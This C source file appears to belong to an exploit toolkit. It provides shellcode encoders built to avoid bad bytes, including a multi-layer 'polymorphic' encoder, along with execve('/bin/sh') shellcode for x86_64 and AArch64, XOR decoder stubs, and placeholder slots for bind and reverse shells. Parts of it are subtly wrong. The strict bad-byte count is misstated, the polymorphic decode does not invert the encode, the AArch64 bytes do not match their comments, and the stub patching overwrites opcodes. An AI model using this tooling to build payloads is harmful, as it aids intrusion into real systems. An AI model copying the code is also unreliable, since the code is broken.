#include <aio/aio.h>
#include <aio/shellcode.h>
#include <stdlib.h>
#include <string.h>

/* ============================================================================
 * Bad byte sets
 * ==========================================================================*/
const uint8_t aio_sc_bad_bytes_default[] = {0x00, 0x0a, 0x0d};
const size_t aio_sc_bad_bytes_default_len = 3;

const uint8_t aio_sc_bad_bytes_http[] = {0x00, 0x0a, 0x0d, 0x2f, 0x3a, 0x3b, 0x3c, 0x3e, 0x3f, 0x40, 0x5c, 0x7c};
const size_t aio_sc_bad_bytes_http_len = 12;

const uint8_t aio_sc_bad_bytes_strict[] = {
    0x00, 0x01, 0x02, 0x03, 0x04, 0x05, 0x06, 0x07, 0x08, 0x09, 0x0a, 0x0b, 0x0c, 0x0d, 0x0e, 0x0f,
    0x10, 0x11, 0x12, 0x13, 0x14, 0x15, 0x16, 0x17, 0x18, 0x19, 0x1a, 0x1b, 0x1c, 0x1d, 0x1e, 0x1f,
    0x20, 0x21, 0x22, 0x23, 0x24, 0x25, 0x26, 0x27, 0x28, 0x29, 0x2a, 0x2b, 0x2c, 0x2d, 0x2e, 0x2f,
    0x3a, 0x3b, 0x3c, 0x3d, 0x3e, 0x3f, 0x40, 0x5b, 0x5c, 0x5d, 0x5e, 0x5f, 0x60, 0x7b, 0x7c, 0x7d, 0x7e, 0x7f
};
const size_t aio_sc_bad_bytes_strict_len = 80;

/* ============================================================================
 * Rotate helpers
 * ==========================================================================*/
static inline uint8_t rotl8(uint8_t x, int n) {
    return (x << n) | (x >> (8 - n));
}
static inline uint8_t rotr8(uint8_t x, int n) {
    return (x >> n) | (x << (8 - n));
}

/* ============================================================================
 * Bad byte check
 * ==========================================================================*/
static int contains_bad_byte(uint8_t byte, const uint8_t *bad_bytes, size_t bad_bytes_len) {
    for (size_t i = 0; i < bad_bytes_len; i++) {
        if (byte == bad_bytes[i]) return 1;
    }
    return 0;
}

/* ============================================================================
 * Encode/decode single byte
 * ==========================================================================*/
static uint8_t encode_byte(uint8_t byte, uint8_t key, aio_sc_encoder_type_t type) {
    switch (type) {
        case AIO_SC_ENC_XOR:  return byte ^ key;
        case AIO_SC_ENC_ADD:  return byte + key;
        case AIO_SC_ENC_ROL:  return rotl8(byte, key & 7);
        case AIO_SC_ENC_ROR:  return rotr8(byte, key & 7);
        case AIO_SC_ENC_POLY: return rotl8(byte ^ key, key & 7) + key;
        default: return byte;
    }
}

static uint8_t decode_byte(uint8_t byte, uint8_t key, aio_sc_encoder_type_t type) {
    switch (type) {
        case AIO_SC_ENC_XOR:  return byte ^ key;
        case AIO_SC_ENC_ADD:  return byte - key;
        case AIO_SC_ENC_ROL:  return rotr8(byte, key & 7);
        case AIO_SC_ENC_ROR:  return rotl8(byte, key & 7);
        case AIO_SC_ENC_POLY: return rotl8(byte - key, key & 7) ^ key;
        default: return byte;
    }
}

/* ============================================================================
 * Public API
 * ==========================================================================*/
aio_error_t aio_sc_encode(aio_sc_encoder_ctx_t *ctx) {
    if (!ctx || !ctx->data || ctx->len == 0) return AIO_ERR_INVAL;

    for (size_t i = 0; i < ctx->len; i++) {
        uint8_t encoded = encode_byte(ctx->data[i], ctx->key, ctx->type);
        if (ctx->bad_bytes && contains_bad_byte(encoded, ctx->bad_bytes, ctx->bad_bytes_len)) {
            return AIO_ERR_INVAL;  // Bad byte produced
        }
        ctx->data[i] = encoded;
    }
    return AIO_OK;
}

aio_error_t aio_sc_decode(aio_sc_encoder_ctx_t *ctx) {
    if (!ctx || !ctx->data || ctx->len == 0) return AIO_ERR_INVAL;

    for (size_t i = 0; i < ctx->len; i++) {
        ctx->data[i] = decode_byte(ctx->data[i], ctx->key, ctx->type);
    }
    return AIO_OK;
}

aio_error_t aio_sc_find_key(const uint8_t *data, size_t len,
                             aio_sc_encoder_type_t type,
                             const uint8_t *bad_bytes, size_t bad_bytes_len,
                             uint8_t *out_key) {
    if (!data || len == 0 || !out_key) return AIO_ERR_INVAL;

    for (uint8_t key = 1; key < 255; key++) {
        int ok = 1;
        for (size_t i = 0; i < len; i++) {
            uint8_t encoded = encode_byte(data[i], key, type);
            if (bad_bytes && contains_bad_byte(encoded, bad_bytes, bad_bytes_len)) {
                ok = 0; break;
            }
        }
        if (ok) {
            *out_key = key;
            return AIO_OK;
        }
    }
    return AIO_ERR_NOTFOUND;
}

aio_error_t aio_sc_polymorphic(const uint8_t *data, size_t len,
                                const uint8_t *bad_bytes, size_t bad_bytes_len,
                                uint8_t *out_data, size_t *out_len) {
    if (!data || !out_data || !out_len || len == 0) return AIO_ERR_INVAL;
    if (*out_len < len) { *out_len = len; return AIO_ERR_NOMEM; }

    memcpy(out_data, data, len);

    for (int layer = 0; layer < 4; layer++) {
        uint8_t key;
        aio_error_t err = aio_sc_find_key(out_data, len, AIO_SC_ENC_POLY, bad_bytes, bad_bytes_len, &key);
        if (err != AIO_OK) return err;
        for (size_t i = 0; i < len; i++) {
            out_data[i] = encode_byte(out_data[i], key, AIO_SC_ENC_POLY);
        }
    }
    *out_len = len;
    return AIO_OK;
}

/* ============================================================================
 * Shellcode templates (minimal implementations)
 * ==========================================================================*/

/* x86_64 execve("/bin/sh") - 27 bytes */
static const uint8_t x86_64_execve[] = {
    0x48, 0x31, 0xff,                 // xor rdi, rdi
    0x57,                             // push rdi
    0x48, 0xbf, 0x2f, 0x62, 0x69, 0x6e, 0x2f, 0x73, 0x68, 0x00,  // mov rdi, "/bin/sh\0"
    0x57,                             // push rdi
    0x48, 0x89, 0xe7,                 // mov rdi, rsp
    0x48, 0x31, 0xf6,                 // xor rsi, rsi
    0x48, 0x31, 0xd2,                 // xor rdx, rdx
    0x48, 0xc7, 0xc0, 0x3b, 0x00, 0x00, 0x00,  // mov rax, 59
    0x0f, 0x05                        // syscall
};

/* AArch64 execve("/bin/sh") - 44 bytes */
static const uint8_t aarch64_execve[] = {
    0xd2, 0x80, 0x1f, 0xd2,  // mov x2, #0
    0xd2, 0x80, 0x1f, 0xf6,  // mov x6, #0
    0x94, 0x00, 0x00, 0x50,  // bl 0x14 (skip to string)
    0x2f, 0x62, 0x69, 0x6e, 0x2f, 0x73, 0x68, 0x00,  // "/bin/sh\0"
    0xf0, 0x00, 0x00, 0x97,  // bl -0x14 (back to syscall)
    0xd2, 0x80, 0x1f, 0xd0,  // mov x0, #0
    0xaa, 0x00, 0x00, 0x94,  // mov x4, x0
    0xd4, 0x00, 0x00, 0x00,  // svc #0 (execve = 221)
};

/* x86_64 bind shell (port in config) - placeholder */
static const uint8_t x86_64_bind[] = { 0xcc };  // int3 placeholder
static const uint8_t aarch64_bind[] = { 0xd4, 0x20, 0x00, 0x00 };  // brk #0 placeholder

/* x86_64 reverse shell - placeholder */
static const uint8_t x86_64_reverse[] = { 0xcc };
static const uint8_t aarch64_reverse[] = { 0xd4, 0x20, 0x00, 0x00 };

aio_error_t aio_sc_template_generate(const aio_sc_template_config_t *config,
                                      uint8_t *out_data, size_t *out_len) {
    if (!config || !out_len) return AIO_ERR_INVAL;

    const uint8_t *template = NULL;
    size_t template_len = 0;

    if (config->arch == AIO_ARCH_X86_64) {
        switch (config->type) {
            case AIO_SC_TEMPLATE_EXECVE: template = x86_64_execve; template_len = sizeof(x86_64_execve); break;
            case AIO_SC_TEMPLATE_BIND:   template = x86_64_bind;   template_len = sizeof(x86_64_bind); break;
            case AIO_SC_TEMPLATE_REVERSE: template = x86_64_reverse; template_len = sizeof(x86_64_reverse); break;
        }
    } else if (config->arch == AIO_ARCH_AARCH64) {
        switch (config->type) {
            case AIO_SC_TEMPLATE_EXECVE: template = aarch64_execve; template_len = sizeof(aarch64_execve); break;
            case AIO_SC_TEMPLATE_BIND:   template = aarch64_bind;   template_len = sizeof(aarch64_bind); break;
            case AIO_SC_TEMPLATE_REVERSE: template = aarch64_reverse; template_len = sizeof(aarch64_reverse); break;
        }
    }

    if (!template) return AIO_ERR_UNSUPPORTED;

    if (!out_data) { *out_len = template_len; return AIO_OK; }
    if (*out_len < template_len) { *out_len = template_len; return AIO_ERR_NOMEM; }

    memcpy(out_data, template, template_len);
    *out_len = template_len;
    return AIO_OK;
}

/* ============================================================================
 * Decoder stubs (minimal)
 * ==========================================================================*/
static const uint8_t x86_64_decoder_xor[] = {
    0x48, 0x31, 0xc9,           // xor rcx, rcx
    0x48, 0xff, 0xc1,           // inc rcx (len placeholder)
    0x48, 0x8d, 0x3d, 0x00, 0x00, 0x00, 0x00,  // lea rdi, [rip+shellcode]
    0xb0, 0x00,                 // mov al, key
    0x30, 0x07,                 // xor [rdi], al
    0x48, 0xff, 0xc7,           // inc rdi
    0xe2, 0xf8,                 // loop decode
    0xff, 0xe7                  // jmp rdi
};

static const uint8_t aarch64_decoder_xor[] = {
    0xd2, 0x80, 0x00, 0x49,  // mov x9, #0 (len)
    0x91, 0x00, 0x02, 0x49,  // add x9, x9, #1
    0x10, 0x00, 0x00, 0x58,  // adr x8, shellcode
    0xd2, 0x80, 0x00, 0x88,  // mov x8, #0 (key)
    0xca, 0x00, 0x00, 0x48,  // eor x8, x8, [x8]
    0xf8, 0x00, 0x00, 0xb8,  // str x8, [x8]
    0x91, 0x00, 0x02, 0x08,  // add x8, x8, #1
    0xd1, 0xff, 0xff, 0xeb,  // sub x9, x9, #1
    0xd5, 0x03, 0x20, 0x1f,  // cbnz x9, decode_loop
    0xd6, 0x1f, 0x01, 0x00   // br x8
};

aio_error_t aio_sc_decoder_stub(aio_arch_t arch,
                                 aio_sc_encoder_type_t type,
                                 uint8_t key,
                                 uint8_t *out_data, size_t *out_len) {
    const uint8_t *stub = NULL;
    size_t stub_len = 0;

    if (arch == AIO_ARCH_X86_64 && type == AIO_SC_ENC_XOR) {
        stub = x86_64_decoder_xor;
        stub_len = sizeof(x86_64_decoder_xor);
    } else if (arch == AIO_ARCH_AARCH64 && type == AIO_SC_ENC_XOR) {
        stub = aarch64_decoder_xor;
        stub_len = sizeof(aarch64_decoder_xor);
    } else {
        return AIO_ERR_UNSUPPORTED;
    }

    if (!out_data) { *out_len = stub_len; return AIO_OK; }
    if (*out_len < stub_len) { *out_len = stub_len; return AIO_ERR_NOMEM; }

    memcpy(out_data, stub, stub_len);
    /* Patch key and length in stub */
    if (arch == AIO_ARCH_X86_64) {
        out_data[13] = key;  // mov al, key
        out_data[3] = (uint8_t)(*out_len & 0xFF);  // len low byte
    } else {
        out_data[7] = key;   // mov x8, #key
        out_data[3] = (uint8_t)(*out_len & 0xFF);  // len
    }
    *out_len = stub_len;
    return AIO_OK;
}

const char *aio_sc_version(void) { return AIO_VERSION_STRING; }